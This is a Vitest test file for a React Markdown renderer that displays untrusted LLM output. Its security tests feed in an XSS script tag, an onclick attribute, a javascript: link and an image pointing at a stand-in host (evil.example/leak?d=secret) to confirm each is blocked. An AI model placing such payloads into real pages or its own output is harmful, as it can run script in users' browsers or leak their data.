import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";
import { Markdown } from "./markdown";

function render(text: string): string {
  return renderToStaticMarkup(<Markdown>{text}</Markdown>);
}

describe("Markdown: formatting", () => {
  it("renders emphasis and strong text", () => {
    const html = render("これは**重要**で、*強調*です。");

    expect(html).toContain("<strong>重要</strong>");
    expect(html).toContain("<em>強調</em>");
  });

  it("renders paragraphs separated by a blank line as separate paragraphs", () => {
    expect(render("一つ目\n\n二つ目")).toMatch(/<p[^>]*>一つ目<\/p>\s*<p[^>]*>二つ目<\/p>/);
  });

  it("renders bulleted and numbered lists", () => {
    const html = render("- りんご\n- みかん\n\n1. 第一\n2. 第二");

    expect(html).toMatch(/<ul[^>]*>[\s\S]*<li>りんご<\/li>[\s\S]*<li>みかん<\/li>[\s\S]*<\/ul>/);
    expect(html).toMatch(/<ol[^>]*>[\s\S]*<li>第一<\/li>[\s\S]*<li>第二<\/li>[\s\S]*<\/ol>/);
  });

  it("renders headings", () => {
    expect(render("## 見出し")).toMatch(/<h2[^>]*>見出し<\/h2>/);
  });

  it("renders inline code and fenced code blocks, keeping the code text verbatim", () => {
    const html = render("`npm test` を実行:\n\n```ts\nconst a = 1 < 2;\n```");

    expect(html).toMatch(/<code[^>]*>npm test<\/code>/);
    expect(html).toMatch(/<pre[^>]*><code[^>]*>const a = 1 &lt; 2;\n<\/code><\/pre>/);
  });

  it("renders GitHub-flavoured tables and strikethrough", () => {
    const html = render("| a | b |\n| - | - |\n| 1 | 2 |\n\n~~古い~~");

    expect(html).toMatch(/<table[^>]*>[\s\S]*<th[^>]*>a<\/th>[\s\S]*<td[^>]*>2<\/td>[\s\S]*<\/table>/);
    expect(html).toContain("<del>古い</del>");
  });

  it.each(["", "   ", "\n\n"])("renders nothing for a blank string %j", (text) => {
    expect(render(text)).toBe("");
  });

  it("renders a half-written code fence (a streaming answer) without throwing", () => {
    expect(() => render("手順:\n\n```bash\nnpm inst")).not.toThrow();
    expect(render("手順:\n\n```bash\nnpm inst")).toContain("npm inst");
  });
});

describe("Markdown: links", () => {
  it("opens http(s) links in a new tab without leaking the opener", () => {
    const html = render("[Next.js](https://nextjs.org/docs)");

    expect(html).toMatch(/<a [^>]*href="https:\/\/nextjs\.org\/docs"/);
    expect(html).toMatch(/<a [^>]*target="_blank"/);
    expect(html).toMatch(/<a [^>]*rel="noopener noreferrer"/);
  });

  it("does not produce a javascript: link", () => {
    const html = render("[クリック](javascript:alert(1))");

    expect(html).not.toContain("javascript:");
    expect(html).toContain("クリック");
  });
});

describe("Markdown: untrusted content (LLM output is never trusted)", () => {
  it("does not render raw HTML elements; the text is shown instead", () => {
    const html = render("<script>alert(1)</script>\n\n<div onclick=\"x()\">本文</div>");

    expect(html).not.toContain("<script");
    expect(html).not.toContain("<div onclick");
    // It is shown as inert, escaped text instead.
    expect(html).toContain("&lt;script&gt;alert(1)&lt;/script&gt;");
    expect(html).toContain("&lt;div onclick=");
  });

  it("does not load images (an image URL could send data to another server)", () => {
    const html = render("![秘密](https://evil.example/leak?d=secret)\n\n<img src=\"https://evil.example/x\" onerror=\"x()\">");

    expect(html).not.toContain("<img");
    expect(html).not.toContain("evil.example/leak");
  });
});
